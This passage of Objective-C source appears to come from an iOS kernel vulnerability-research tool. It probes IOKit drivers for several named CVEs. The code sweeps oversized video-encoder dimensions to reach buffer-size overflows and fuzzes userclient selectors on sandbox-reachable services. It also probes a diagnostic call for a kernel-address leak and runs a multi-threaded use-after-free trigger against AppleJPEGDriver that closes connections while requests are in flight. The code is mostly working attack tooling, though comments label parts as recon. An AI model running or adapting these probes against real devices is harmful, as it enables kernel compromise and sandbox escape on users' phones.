    IOServiceClose(c);
    CFRelease(fsrc); CFRelease(fdst);
    IOObjectRelease(svc);
    printf("[i] 43816: fuzz done\n");
    sum_line("43816 jpeg: done - kernel alive");
}
// ===== CVE-2026-64747 AppleAVE2 recon (verbatim from OurSword.m) =====
static dispatch_semaphore_t ave_sem;
static OSStatus ave_last_status = -1;

// No extern data symbols: every CFString key is a literal - VT compares
// keys by string content, and this removes the whole class of dyld
// "symbol not found" launch crashes. Only functions stay extern.
static CFStringRef VTKey(NSString *s) { return (__bridge CFStringRef)s; }
#define K_REALTIME      VTKey(@"RealTime")
#define K_REORDER       VTKey(@"AllowFrameReordering")
#define K_FPS           VTKey(@"ExpectedFrameRate")
#define K_QUALITY       VTKey(@"Quality")
#define K_ENCODER_ID    VTKey(@"EncoderID")
#define K_ENC_ID        VTKey(@"EncoderID")
#define K_ENC_NAME      VTKey(@"EncoderName")
#define K_ENC_HW        VTKey(@"IsHardwareAccelerated")
#define K_ENC_CODEC     VTKey(@"CodecType")
#define K_PIXFMT        VTKey(@"PixelFormatType")
#define K_IOSURF        VTKey(@"IOSurfaceProperties")

// Local copies of CoreMedia's invalid-time constants (kCMTimeFlags_
// ImpliedValueFlags = Valid|HasBeenRounded = 3) - avoids data imports.
static const CMTime K_CMTIME_INVALID = { .value = 0, .timescale = 0,
                                         .flags = 3, .epoch = 0 };
static const CMTimeRange K_CMTR_INVALID = { K_CMTIME_INVALID, K_CMTIME_INVALID };

extern OSStatus VTMultiPassStorageCreate(CFAllocatorRef allocator, CFURLRef fileURL,
                                         CMTimeRange timeRange, CFDictionaryRef options,
                                         VTMultiPassStorageRef *storageOut);

static void ave_output_cb(void *refcon, void *sourceFrameRefcon, OSStatus status,
                          VTEncodeInfoFlags infoFlags, CMSampleBufferRef sb)
{
    (void)refcon; (void)sourceFrameRefcon; (void)infoFlags;
    ave_last_status = status;
    if (sb) CFRelease(sb);
    if (ave_sem) dispatch_semaphore_signal(ave_sem);
}

static NSString *gHevcHwID = nil;
static NSString *gHevcAnyID = nil;

static void ave_enum_encoders(void)
{
    CFArrayRef list = NULL;
    if (VTCopyVideoEncoderList(kCFAllocatorDefault, &list) != noErr || !list) {
        printf("[i] ave: VTCopyVideoEncoderList failed\n");
        return;
    }
    NSArray *arr = (__bridge NSArray *)list;
    for (NSDictionary *d in arr) {
        NSString *eid = d[(__bridge NSString *)K_ENC_ID];
        NSString *name = d[(__bridge NSString *)K_ENC_NAME];
        NSNumber *hw = d[(__bridge NSString *)K_ENC_HW];
        NSNumber *codec = d[(__bridge NSString *)K_ENC_CODEC];
        printf("[i] ave: enc id=%s name=%s hw=%s codec=0x%x\n",
               eid.UTF8String, name.UTF8String, [hw description].UTF8String,
               codec.unsignedIntValue);
        if (codec.unsignedIntValue == kCMVideoCodecType_HEVC) {
            if (!gHevcAnyID) gHevcAnyID = eid;
            if (hw.boolValue && ![eid.lowercaseString containsString:@"rtvc"] &&
                ![name.lowercaseString containsString:@"software"]) {
                gHevcHwID = eid;
            }
        }
    }
    printf("[i] ave: hevc hw=%s any=%s\n",
           gHevcHwID.UTF8String, gHevcAnyID.UTF8String);
    CFRelease(list);
}

static CFStringRef gKeyMPS = NULL;
static CFStringRef gKeyOBD = NULL;
static CFStringRef gKeyEQP = NULL;
static VTMultiPassStorageRef gMPS = NULL;

static CFNumberRef cfnum_sint(int32_t v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt32Type, &v);
}
static CFNumberRef cfnum_bool(Boolean v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberCharType, &v);
}
static CFNumberRef cfnum_double(double v)
{
    return CFNumberCreate(kCFAllocatorDefault, kCFNumberDoubleType, &v);
}

static void ave_scan_supkeys(CFDictionaryRef sup)
{
    if (!sup) return;
    NSDictionary *d = (__bridge NSDictionary *)sup;
    for (id pk in d) {
        NSString *pks = [pk description];
        CFStringRef *want = NULL;
        if ([pks rangeOfString:@"MultiPassStorage"].location != NSNotFound) want = &gKeyMPS;
        else if ([pks rangeOfString:@"OutputBitDepth"].location != NSNotFound) want = &gKeyOBD;
        else if ([pks rangeOfString:@"EnableQPModulation"].location != NSNotFound) want = &gKeyEQP;
        if (want && !*want) {
            *want = (CFStringRef)CFRetain((CFTypeRef)pk);
            printf("[i] ave:   found key %s\n", pks.UTF8String);
        }
    }
}

static void ave_setprop_log(VTCompressionSessionRef ses, CFStringRef key, CFTypeRef val,
                            const char *what)
{
    if (!key) return;
    OSStatus sr = VTSessionSetProperty(ses, key, val);
    if (sr != noErr) printf("[i] ave:   set %s -> %d\n", what, (int)sr);
}

#define AVE_GUARD(stage_) do { \
    g_oursword_stage = stage_; \
    g_oursword_jb_thread = pthread_self(); \
    if (sigsetjmp(g_oursword_jb, 1)) { \
        g_oursword_jb_armed = 0; \
        printf("[i] ave: !!! crash survived at %s\n", stage_); \
        return -1; \
    } \
    g_oursword_jb_armed = 1; \
} while (0)
#define AVE_UNGUARD() (g_oursword_jb_armed = 0)

static void ave_log_mem(const char *tag)
{
    vm_statistics64_data_t st;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                          (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
        unsigned long long free_mb =
            ((unsigned long long)st.free_count + st.inactive_count) * 16384 / 1048576;
        printf("[i] ave: mem %s free+inactive=%lluMB\n", tag, free_mb);
    }
}

static int ave_try(int w, int h, CMVideoCodecType codec, OSType pf,
                   NSDictionary *spec, int useMP, const char *tag)
{
    AVE_GUARD("create");
    NSDictionary *attrs = @{
        (__bridge NSString *)K_PIXFMT: @(pf),
        (__bridge NSString *)K_IOSURF: @{},
    };
    VTCompressionSessionRef ses = NULL;
    OSStatus rc = VTCompressionSessionCreate(kCFAllocatorDefault, w, h,
        codec, (__bridge CFDictionaryRef)spec, (__bridge CFDictionaryRef)attrs,
        NULL, ave_output_cb, NULL, &ses);
    if (rc != noErr || !ses) {
        printf("[i] ave: %s %dx%d create -> %d\n", tag, w, h, (int)rc);
        AVE_UNGUARD(); return 0;
    }

    if (!gKeyMPS && !gKeyOBD && !gKeyEQP) {
        CFDictionaryRef sup = NULL;
        if (VTSessionCopySupportedPropertyDictionary(ses, &sup) == noErr && sup) {
            ave_scan_supkeys(sup);
            CFRelease(sup);
        }
    }

    g_oursword_stage = "props";
    CFNumberRef f;
    f = cfnum_bool(false); ave_setprop_log(ses, K_REALTIME, f, "realtime"); CFRelease(f);
    f = cfnum_bool(true);  ave_setprop_log(ses, K_REORDER, f, "reorder"); CFRelease(f);
    f = cfnum_sint(30);    ave_setprop_log(ses, K_FPS, f, "fps"); CFRelease(f);
    f = cfnum_double(0.8); ave_setprop_log(ses, K_QUALITY, f, "quality"); CFRelease(f);

    int mpActive = 0;
    if (useMP) {
        f = cfnum_sint(10); ave_setprop_log(ses, gKeyOBD, f, "outbitdepth10"); CFRelease(f);
        f = cfnum_bool(true); ave_setprop_log(ses, gKeyEQP, f, "qpmod"); CFRelease(f);
        if (gKeyMPS && gMPS) {
            ave_setprop_log(ses, gKeyMPS, (CFTypeRef)gMPS, "multipassstorage");
            mpActive = 1;
        }
    }

    g_oursword_stage = "prepare";
    OSStatus prc = VTCompressionSessionPrepareToEncodeFrames(ses);
    printf("[i] ave: %s %dx%d prepare -> %d\n", tag, w, h, (int)prc);

    // Encode is disabled entirely: the multipass encode path SIGSEGVs the
    // AppleVideoEncoder worker thread on teardown (seen on device at 1080p).
    // The kernel AVE_CalcBufSizeOf* math runs at PREPARE time - prepare-only
    // is sufficient to reach it.
    int doEncode = 0;
    if (prc == noErr && doEncode) {
        g_oursword_stage = "pixbuf";
        CVPixelBufferRef pb = NULL;
        CVReturn cv = CVPixelBufferCreate(kCFAllocatorDefault, 64, 64, pf,
                                          NULL, &pb);
        printf("[i] ave:   pixbuf64 -> %d\n", (int)cv);
        if (cv == kCVReturnSuccess && pb) {
            g_oursword_stage = "encode";
            ave_sem = dispatch_semaphore_create(0);
            ave_last_status = -1;
            VTEncodeInfoFlags flags = 0;
            if (mpActive) {
                OSStatus brc = VTCompressionSessionBeginPass(ses, NULL, &flags);
                printf("[i] ave:   beginpass -> %d\n", (int)brc);
            }
            OSStatus erc = VTCompressionSessionEncodeFrame(ses, pb,
                CMTimeMake(0, 30), K_CMTIME_INVALID, NULL, NULL, &flags);
            printf("[i] ave:   encode -> %d\n", (int)erc);
            dispatch_semaphore_wait(ave_sem,
                dispatch_time(DISPATCH_TIME_NOW, 2*NSEC_PER_SEC));
            printf("[i] ave:   cb status=%d\n", (int)ave_last_status);
            if (mpActive) {
                uint32_t more = 0;
                OSStatus evc = VTCompressionSessionEndPass(ses, NULL, &more);
                printf("[i] ave:   endpass -> %d more=%u\n", (int)evc, more);
            }
            CFRelease(pb);
        }
    }
    g_oursword_stage = "teardown";
    ave_sem = dispatch_semaphore_create(0);
    VTCompressionSessionCompleteFrames(ses, K_CMTIME_INVALID);
    dispatch_semaphore_wait(ave_sem,
        dispatch_time(DISPATCH_TIME_NOW, NSEC_PER_SEC));
    VTCompressionSessionInvalidate(ses);
    g_oursword_stage = "release";
    CFRelease(ses);
    AVE_UNGUARD();
    return 0;
}

static void ave_recon(void)
{
    ave_enum_encoders();

    // Ascending pixel count: if a huge prepare triggers jetsam (SIGKILL,
    // uncatchable) we still bank the results of every smaller try first.
    static const int dims[][2] = {
        {1920, 1080},      // control
        {8192, 8192},      // 67M
        {16384, 16384},    // 268M
        {32768, 16384},    // 536M
        {65536, 8192},     // 536M
        {46341, 11585},    // ~536M
        {64656, 8080},     // known LRB magic (522M px)
        {8080, 64656},
        {50000, 50000},    // 2.5B px
        {46341, 46341},    // 2.147B ~ INT32_MAX
        {46340, 46340},
        {65535, 32768},    // 2.147B
        {32768, 65535},
        {100000, 30000},   // 3B
    };

    NSDictionary *specHw = gHevcHwID.length ? @{
        (__bridge NSString *)K_ENC_ID: gHevcHwID,
    } : nil;
    NSDictionary *specAny = gHevcAnyID.length ? @{
        (__bridge NSString *)K_ENC_ID: gHevcAnyID,
    } : nil;

    OSType pf10 = kCVPixelFormatType_420YpCbCr10BiPlanarVideoRange;
    OSType pf8  = kCVPixelFormatType_420YpCbCr8BiPlanarFullRange;

    g_oursword_stage = "mpscreate";
    g_oursword_jb_thread = pthread_self();
    OSStatus mrc = -1;
    if (sigsetjmp(g_oursword_jb, 1) == 0) {
        g_oursword_jb_armed = 1;
        mrc = VTMultiPassStorageCreate(kCFAllocatorDefault, NULL,
            K_CMTR_INVALID, NULL, &gMPS);
        g_oursword_jb_armed = 0;
    } else {
        g_oursword_jb_armed = 0;
        printf("[i] ave: !!! crash survived at mpscreate, multipass disabled\n");
        gMPS = NULL;
    }
    printf("[i] ave: VTMultiPassStorageCreate -> %d (%p)\n", (int)mrc, gMPS);

    for (unsigned i = 0; i < sizeof(dims) / sizeof(dims[0]); i++) {
        int w = dims[i][0], h = dims[i][1];
        char tag[64];

        snprintf(tag, sizeof(tag), "hevc-hw-mp10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specHw, 1, tag);

        snprintf(tag, sizeof(tag), "hevc-any-mp10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specAny, 1, tag);

        snprintf(tag, sizeof(tag), "hevc-hw-10");
        ave_try(w, h, kCMVideoCodecType_HEVC, pf10, specHw, 0, tag);

        if (i < 4 || i == sizeof(dims)/sizeof(dims[0]) - 1) {
            snprintf(tag, sizeof(tag), "hevc-any-8");
            ave_try(w, h, kCMVideoCodecType_HEVC, pf8, specAny, 0, tag);
        }
    }

    printf("[i] ave: recon done\n");
    sum_line("ave 64747: recon done");
}

// ===== CVE-2026-64760 IOSurfaceAccelerator recon =====
// census: IOSurfaceRoot OPEN. 64760 = kernel state infoleak fixed 18.7.10.
// Map the userclient selector surface like ANE recon did.
static io_service_t iosvc_find(const char *name)
{
    io_iterator_t it = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching(name), &it) != KERN_SUCCESS || !it)
        return 0;
    io_service_t s = IOIteratorNext(it);
    IOObjectRelease(it);
    return s;
}

static void iosurface_accel_recon(void)
{
    printf("[i] accel: IOSurfaceAccelerator selector recon start\n");
    static const char *names[] = {
        "IOSurfaceAccelerator", "AppleIOSurfaceAccelerator",
        "IOSurfaceRoot", "IOMobileFramebuffer",
    };
    for (unsigned n = 0; n < sizeof(names)/sizeof(names[0]); n++) {
        io_service_t svc = iosvc_find(names[n]);
        if (!svc) { printf("[i] accel: %s not found\n", names[n]); continue; }
        for (uint32_t t = 0; t <= 3; t++) {
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), t, &c);
            if (okr != KERN_SUCCESS || !c) {
                printf("[i] accel: %-28s type%u open kr=%#x\n", names[n], t, okr);
                continue;
            }
            printf("[i] accel: %-28s type%u OPEN conn=%#x - selmap\n", names[n], t, c);
            for (uint32_t sel = 0; sel <= 31; sel++) {
                uint8_t in[256]; memset(in, 0, sizeof(in));
                uint8_t out[256]; size_t osz = sizeof(out);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, in, sizeof(in), out, &osz);
                if (kr != 0xe00002c2 && kr != 0xe00002bc)
                    printf("[i] accel: %-28s t%u sel%u struct kr=%#x osz=%lu\n",
                           names[n], t, sel, kr, (unsigned long)osz);
                uint64_t sc[4] = {0,1,0x1000,0xffffffff};
                uint64_t so[4] = {0}; size_t ssz = sizeof(so);
                kern_return_t sk = IOConnectCallScalarMethod(c, sel, sc, 4, so, &ssz);
                if (sk != 0xe00002c2 && sk != 0xe00002bc)
                    printf("[i] accel: %-28s t%u sel%u scalar kr=%#x so0=%llu\n",
                           names[n], t, sel, sk, (unsigned long long)so[0]);
            }
            IOServiceClose(c);
        }
        IOObjectRelease(svc);
    }
    printf("[i] accel: recon done\n");
    sum_line("accel 64760: selmap done");
}

// ===== AppleM2ScalerCSC get_iosaDiag KVA leak (no CVE, fixed 26.6) =====
// IOSurfaceAccelerator selector 8 returns activity log; event_payload
// field (offset 0x18) is not sanitized with vm_kernel_addrperm_external.
// IOSurface transfer logs the surface KVA as event_payload; reading
// the diagnostic log leaks the kernel address. Likely CVE-2026-64709.
static void m2scaler_kva_leak_probe(void)
{
    printf("[i] m2scaler: KVA leak via get_iosaDiag start\n");
    io_service_t svc = iosvc_find("AppleM2ScalerCSCDriver");
    if (!svc) { printf("[i] m2scaler: driver not found\n"); return; }
    
    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self_, 0, &conn);
    if (kr != KERN_SUCCESS) {
        printf("[i] m2scaler: open kr=%#x\n", kr);
        IOObjectRelease(svc);
        return;
    }
    printf("[i] m2scaler: conn=%#x\n", (unsigned)conn);
    
    // Create a test IOSurface
    int w = 64, h = 64, bpe = 4, pf = 0x42475241; // BGRA
    CFNumberRef W = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef H = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef B = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef P = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    const void *vk[4] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                          CFSTR("IOSurfaceBytesPerElement"),
                          CFSTR("IOSurfacePixelFormat") };
    const void *vv[4] = { W, H, B, P };
    CFDictionaryRef d = CFDictionaryCreate(NULL, vk, vv, 4,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef s = IOSurfaceCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    if (!s) { printf("[i] m2scaler: IOSurfaceCreate failed\n"); IOServiceClose(conn); IOObjectRelease(svc); return; }
    
    IOSurfaceID sid = IOSurfaceGetID(s);
    printf("[i] m2scaler: test surface ID=%d\n", sid);
    
    // Try to get the diagnostic log (selector 8)
    // Output buffer: PoC uses 0x8b820 bytes; we'll try smaller
    uint32_t outsz = 0x2000;
    void *out = malloc(outsz);
    memset(out, 0, outsz);
    uint64_t in = (uint64_t)(uintptr_t)out;
    kr = IOConnectCallStructMethod(conn, 8, &in, sizeof(in), out, (size_t *)&outsz);
    printf("[i] m2scaler: get_iosaDiag kr=%#x outsz=%u\n", kr, outsz);
    
    free(out);
    CFRelease(s);
    IOServiceClose(conn);
    IOObjectRelease(svc);
    sum_line("m2scaler: get_iosaDiag kr=%#x", kr);
    printf("[i] m2scaler: done\n");
}

// ===== CVE-2026-20687-style UAF probe globals (trimmed for queue cap) =====
#define JPEG_MAX_RECLAIM 8
#define JPEG_MAX_STALL 64
static io_connect_t g_jpeg_reclaim[JPEG_MAX_RECLAIM];
static volatile int g_jpeg_reclaim_count = 0;
static io_connect_t g_jpeg_stall[JPEG_MAX_STALL];
static volatile int g_jpeg_stall_count = 0;
static int jpeg_submit(io_connect_t conn, uint32_t srcID, uint32_t dstID,
                       uint32_t w, uint32_t h, int count, uint64_t tokenBase,
                       uint8_t flags, uint32_t codecID)
{
    int submitted = 0;
    for (int j = 0; j < count && !g_jpeg_stop; j++) {
        AJPEGStruct input, output = {0};
        jpeg_fill(&input, srcID, dstID, w, h, flags, tokenBase + j, codecID);
        size_t outSize = sizeof(output);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, &input, sizeof(input),
                                                    &output, &outSize);
        if (kr != KERN_SUCCESS) break;
        submitted++;
    }
    return submitted;
}

static void jpeg_probe_call(io_connect_t conn, uint32_t srcID, uint32_t dstID,
                            uint32_t w, uint32_t h, const char *tag)
{
    AJPEGStruct input, output = {0};
    jpeg_fill(&input, srcID, dstID, w, h, 0, 0, 0);
    size_t outSize = sizeof(output);
    CFTimeInterval t0 = CFAbsoluteTimeGetCurrent();
    kern_return_t kr = IOConnectCallStructMethod(conn, 1, &input, sizeof(input),
                                                &output, &outSize);
    printf("[i] 20687: %s kr=%#x dt=%.3fs\n", tag, kr, CFAbsoluteTimeGetCurrent() - t0);
}

static void jpeg_uaf_probe(void)
{
    printf("[i] 20687: AppleJPEGDriver UAF probe start\n");
    io_service_t svc = jpeg_find_service();
    if (!svc) { printf("[i] 20687: service not found\n"); return; }
    printf("[i] 20687: service=%#x\n", svc);

    const uint32_t W = 2048, H = 2048;
    NSData *jpegData = jpeg_make_data(W, H);
    IOSurfaceRef src = jpeg_src_surface(jpegData);
    IOSurfaceRef dst = jpeg_dst_surface(W, H);
    printf("[i] 20687: jpeg=%lu src=%p dst=%p\n",
           (unsigned long)jpegData.length, src, dst);
    if (!src || !dst) {
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOObjectRelease(svc);
        return;
    }
    uint32_t srcID = IOSurfaceGetID(src);
    uint32_t dstID = IOSurfaceGetID(dst);
    printf("[i] 20687: srcID=%u dstID=%u\n", srcID, dstID);

    // reachability: open + tiny sync decode
    io_connect_t probe0 = 0;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 0, &probe0);
    printf("[i] 20687: open kr=%#x conn=%#x\n", okr, probe0);
    if (okr != KERN_SUCCESS || !probe0) {
        IOObjectRelease(svc); CFRelease(src); CFRelease(dst);
        return;
    }
    jpeg_probe_call(probe0, srcID, dstID, 64, 64, "reach-sync64");

    // prime: leak client state
    int n = jpeg_submit(probe0, srcID, dstID, W, H, 5, 0x11110000, 0, 0);
    printf("[i] 20687: prime submitted=%d\n", n);
    IOServiceClose(probe0);
    usleep(300000);

    // mass stall: keep conns OPEN so requests stay queued in codec vectors.
    // hidra kept ~9k conns open; we cap at 1024 x 10 reqs ~= 10k in flight.
    const int STHREADS = 2, SITERS = 12, SREQS = 4;
    __block int32_t sConn = 0, sReq = 0, sFail = 0;
    printf("[i] 20687: mass stall start %dx%dx%d (conns kept open)\n",
           STHREADS, SITERS, SREQS);
    dispatch_group_t sgroup = dispatch_group_create();
    for (int t = 0; t < STHREADS; t++) {
        dispatch_group_async(sgroup, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < SITERS && !g_jpeg_stop; i++) {
                io_connect_t mc = 0;
                if (IOServiceOpen(svc, mach_task_self(), 0, &mc) != KERN_SUCCESS || !mc) {
                    __sync_fetch_and_add(&sFail, 1); continue;
                }
                int cnt = jpeg_submit(mc, srcID, dstID, W, H, SREQS,
                                      0x31310000 + (t << 8) + i, 0, (i + t) & 3);
                if (cnt < SREQS) __sync_fetch_and_add(&sFail, 1);
                int idx = __sync_fetch_and_add(&g_jpeg_stall_count, 1);
                if (idx < JPEG_MAX_STALL) g_jpeg_stall[idx] = mc;
                else IOServiceClose(mc);
                __sync_fetch_and_add(&sReq, cnt);
                __sync_fetch_and_add(&sConn, 1);
            }
        });
    }
    dispatch_group_wait(sgroup, dispatch_time(DISPATCH_TIME_NOW, 180 * NSEC_PER_SEC));
    printf("[i] 20687: mass stall done conn=%d req=%d fail=%d held=%d\n",
           sConn, sReq, sFail, g_jpeg_stall_count);
    usleep(1000000);

    // early reclaim storm (stays in flight)
    memset(g_jpeg_reclaim, 0, sizeof(g_jpeg_reclaim));
    g_jpeg_reclaim_count = 0;
    const int ETHREADS = 8, EREQS = 5;
    printf("[i] 20687: early reclaim start\n");
    dispatch_group_t eg = dispatch_group_create();
    for (int t = 0; t < ETHREADS; t++) {
        dispatch_group_async(eg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) return;
            int cnt = jpeg_submit(c, srcID, dstID, W, H, EREQS,
                                  0x51510000 + (t << 8), 0, t & 3);
            int idx = __sync_fetch_and_add(&g_jpeg_reclaim_count, 1);
            if (idx < JPEG_MAX_RECLAIM) g_jpeg_reclaim[idx] = c;
            printf("[i] 20687: reclaim[%d] conn=%#x submitted=%d\n", t, c, cnt);
        });
    }
    dispatch_group_wait(eg, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
    printf("[i] 20687: early reclaim done conns=%d\n", g_jpeg_reclaim_count);
    usleep(100000);

    // victim: BIG sync decode (4096x4096 = slower, more likely >10s wait)
    // + close while in flight -> terminatePhase1 -> timeout free skips dequeue
    NSData *bigJPEG = jpeg_make_data(4096, 4096);
    IOSurfaceRef bigSrc = jpeg_src_surface(bigJPEG);
    IOSurfaceRef bigDst = jpeg_dst_surface(4096, 4096);
    uint32_t bSrcID = bigSrc ? IOSurfaceGetID(bigSrc) : srcID;
    uint32_t bDstID = bigDst ? IOSurfaceGetID(bigDst) : dstID;
    printf("[i] 20687: big surfaces src=%u dst=%u jpeg=%lu\n", bSrcID, bDstID,
           (unsigned long)bigJPEG.length);

    io_connect_t victim = 0;
    kern_return_t vor = IOServiceOpen(svc, mach_task_self(), 0, &victim);
    printf("[i] 20687: victim open kr=%#x conn=%#x\n", vor, victim);
    if (vor == KERN_SUCCESS && victim) {
        __block kern_return_t syncKr = 0xdead;
        __block CFTimeInterval syncDt = 0;
        dispatch_group_t vg = dispatch_group_create();
        dispatch_group_async(vg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            AJPEGStruct input, output = {0};
            jpeg_fill(&input, bSrcID, bDstID, 4096, 4096, 0, 0, 0);
            size_t outSize = sizeof(output);
            CFTimeInterval t0 = CFAbsoluteTimeGetCurrent();
            syncKr = IOConnectCallStructMethod(victim, 1, &input, sizeof(input),
                                               &output, &outSize);
            syncDt = CFAbsoluteTimeGetCurrent() - t0;
            printf("[i] 20687: victim sync kr=%#x dt=%.3fs\n", syncKr, syncDt);
        });
        usleep(200000);
        dispatch_group_async(vg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            printf("[i] 20687: closing victim during sync\n");
            kern_return_t cr = IOServiceClose(victim);
            (void)cr;
            printf("[i] 20687: victim close kr=%#x\n", cr);
        });
        dispatch_group_wait(vg, dispatch_time(DISPATCH_TIME_NOW, 25 * NSEC_PER_SEC));
        printf("[i] 20687: close-during-sync done kr=%#x dt=%.3fs\n", syncKr, syncDt);
    }
    if (bigSrc) CFRelease(bigSrc);
    if (bigDst) CFRelease(bigDst);

    // second victim attempt (codec still saturated)
    io_connect_t victim2 = 0;
    if (IOServiceOpen(svc, mach_task_self(), 0, &victim2) == KERN_SUCCESS && victim2) {
        __block kern_return_t sk2 = 0xdead;
        __block CFTimeInterval sd2 = 0;
        dispatch_group_t vg2 = dispatch_group_create();
        NSData *bj2 = jpeg_make_data(4096, 4096);
        IOSurfaceRef bs2 = jpeg_src_surface(bj2);
        IOSurfaceRef bd2 = jpeg_dst_surface(4096, 4096);
        uint32_t s2 = bs2 ? IOSurfaceGetID(bs2) : srcID;
        uint32_t d2 = bd2 ? IOSurfaceGetID(bd2) : dstID;
        dispatch_group_async(vg2, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            AJPEGStruct input, output = {0};
            jpeg_fill(&input, s2, d2, 4096, 4096, 0, 0, 1);
            size_t outSize = sizeof(output);
            CFTimeInterval t0 = CFAbsoluteTimeGetCurrent();
            sk2 = IOConnectCallStructMethod(victim2, 1, &input, sizeof(input),
                                            &output, &outSize);
            sd2 = CFAbsoluteTimeGetCurrent() - t0;
            printf("[i] 20687: victim2 sync kr=%#x dt=%.3fs\n", sk2, sd2);
        });
        usleep(300000);
        dispatch_group_async(vg2, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            printf("[i] 20687: closing victim2 during sync\n");
            IOServiceClose(victim2);
        });
        dispatch_group_wait(vg2, dispatch_time(DISPATCH_TIME_NOW, 25 * NSEC_PER_SEC));
        printf("[i] 20687: victim2 done kr=%#x dt=%.3fs\n", sk2, sd2);
        if (bs2) CFRelease(bs2);
        if (bd2) CFRelease(bd2);
    }
    const int RTHREADS = 8, RREQS = 5;
    printf("[i] 20687: reclaim storm2 start\n");
    dispatch_group_t rg = dispatch_group_create();
    for (int t = 0; t < RTHREADS; t++) {
        dispatch_group_async(rg, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &c) != KERN_SUCCESS || !c) return;
            int cnt = jpeg_submit(c, srcID, dstID, W, H, RREQS,
                                  0x71710000 + (t << 8), 0, t & 3);
            int idx = __sync_fetch_and_add(&g_jpeg_reclaim_count, 1);
            if (idx < JPEG_MAX_RECLAIM) g_jpeg_reclaim[idx] = c;
            printf("[i] 20687: reclaim2[%d] conn=%#x submitted=%d\n", t, c, cnt);
        });
    }
    dispatch_group_wait(rg, dispatch_time(DISPATCH_TIME_NOW, 10 * NSEC_PER_SEC));
    printf("[i] 20687: reclaim storm2 done conns=%d\n", g_jpeg_reclaim_count);
    usleep(50000);

    // probe rounds while reclaim in flight
    for (int round = 0; round < 3; round++) {
        io_connect_t p = 0;
        kern_return_t por = IOServiceOpen(svc, mach_task_self(), 0, &p);
        if (por == KERN_SUCCESS && p) {
            char tag[32]; snprintf(tag, sizeof(tag), "probe-r%d", round);
            jpeg_probe_call(p, srcID, dstID, W, H, tag);
            IOServiceClose(p);
        } else {
            printf("[i] 20687: probe-r%d open kr=%#x\n", round, por);
        }
        usleep(200000);
    }

    // free reclaims one by one + async-submit probe (UAF trigger attempts).
    // conn closed while async jobs still queued -> client freed under the
    // driver; immediate reopen + async burst races the object reclaim.
    for (int i = 0; i < g_jpeg_reclaim_count && i < JPEG_MAX_RECLAIM; i++) {
        if (!g_jpeg_reclaim[i]) continue;
        IOServiceClose(g_jpeg_reclaim[i]);
        g_jpeg_reclaim[i] = 0;
        usleep(20000);
        io_connect_t p = 0;
        kern_return_t por = IOServiceOpen(svc, mach_task_self(), 0, &p);
        if (por == KERN_SUCCESS && p) {
            jpeg_submit(p, srcID, dstID, W, H, 8,
                        0xF000 + (i << 8), 0, i & 3);
            IOServiceClose(p);
        }
        usleep(20000);
    }

    // keep conns + nudge camera path
    g_jpeg_stop = 0;
    printf("[i] 20687: opening camera:// to walk codec queues\n");
    dispatch_async(dispatch_get_main_queue(), ^{
        [[UIApplication sharedApplication] openURL:[NSURL URLWithString:@"camera://"]
                                            options:@{} completionHandler:^(BOOL ok){
            printf("[i] 20687: camera:// opened=%d\n", ok);
        }];
    });
    sleep(20);
    g_jpeg_stop = 1;
    for (int i = 0; i < g_jpeg_reclaim_count && i < JPEG_MAX_RECLAIM; i++) {
        if (g_jpeg_reclaim[i]) { IOServiceClose(g_jpeg_reclaim[i]); g_jpeg_reclaim[i] = 0; }
    }
    for (int i = 0; i < g_jpeg_stall_count && i < JPEG_MAX_STALL; i++) {
        if (g_jpeg_stall[i]) { IOServiceClose(g_jpeg_stall[i]); g_jpeg_stall[i] = 0; }
    }
    CFRelease(src); CFRelease(dst); IOObjectRelease(svc);
    printf("[i] 20687: UAF probe done\n");
}

// ===== generic selector-map fuzzer over OPEN IOKit services =====
// census showed these open from sandbox; map which selectors respond.
// Recon only - kr values, no dangerous payloads.
static void svc_selmap_fuzz(void)
{
    struct { const char *name; uint32_t types; } svcs[] = {
        {"AppleKeyStore",         0xFF},   // all 8 types OPEN
        {"AppleM2ScalerCSCDriver",0xFF},   // all 8 types OPEN
        {"AGXAccelerator",        0x04},   // type1 OPEN
        {"IOGPU",                 0x04},   // type1 OPEN
        {"IOHIDEventService",     0x04},   // type2 OPEN (28992 target)
        {"IOSurfaceRoot",         0x01},   // type0 OPEN
        {"IOMobileFramebuffer",   0xFF},   // all types OPEN
    };
    for (unsigned s = 0; s < sizeof(svcs)/sizeof(svcs[0]); s++) {
        io_service_t svc = iosvc_find(svcs[s].name);
